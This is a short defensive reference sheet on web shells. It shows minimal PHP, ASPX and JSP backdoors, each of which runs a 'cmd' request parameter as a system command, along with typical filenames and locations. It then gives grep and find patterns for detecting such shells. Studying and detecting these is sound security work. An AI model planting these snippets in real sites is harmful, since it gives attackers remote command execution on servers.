# Common Web Shells & Identification

## Popular Web Shells

### PHP Shells

**WSO (Web Shell by Orb)**
```php
<?php
if(isset($_REQUEST['cmd'])){
    echo "<pre>".shell_exec($_REQUEST['cmd'])."</pre>";
}
?>
```
- Filename: wso.php, shell.php, admin.php
- Features: Command execution, file manager
- Size: ~10-50KB

**C99 Shell**
```php
<?php
if($_POST['pass'] == "password"){
    system($_POST['cmd']);
}
?>
```
- Password protected
- File manager
- Database tools

**b374k Shell**
- Large, feature-rich
- GUI interface
- File manager, DB tools
- Size: 300KB+
- Often encoded/obfuscated

### ASPX Shells

**Simple ASPX**
```aspx
<%@ Page Language="C#" %>
<% 
    string cmd = Request["cmd"];
    Process p = Process.Start("cmd.exe");
    p.StandardInput.WriteLine(cmd);
%>
```
- Windows servers
- IIS specific
- Often in aspnet_client directory

### JSP Shells

**Simple JSP**
```jsp
<%@ page import="java.io.*" %>
<% 
    String cmd = request.getParameter("cmd");
    Runtime.getRuntime().exec(cmd);
%>
```
- Java/Tomcat servers
- Often in /webapps/ROOT/

## Shell Detection Signatures

### Search Patterns

```bash
# Find all PHP shells
grep -r "shell_exec\|exec\|system\|passthru" --include="*.php"

# Find password-protected shells
grep -r "password\|pass\|\$_POST\[" --include="*.php"

# Find encoded shells
grep -r "base64_decode\|gzinflate\|eval" --include="*.php"

# Find specific shell names
find / -name "wso.php" -o -name "c99.php" -o -name "r57.php"
```

### File Metadata Clues

```bash
# Suspicious ownership
find / -type f -user www-data -name "*.php" -newer /etc/passwd

# Unusual permissions
find / -type f -name "*.php" -perm /111

# Wrong file type
file /var/www/html/uploads/image.jpg
# Result: PHP script, not image
```

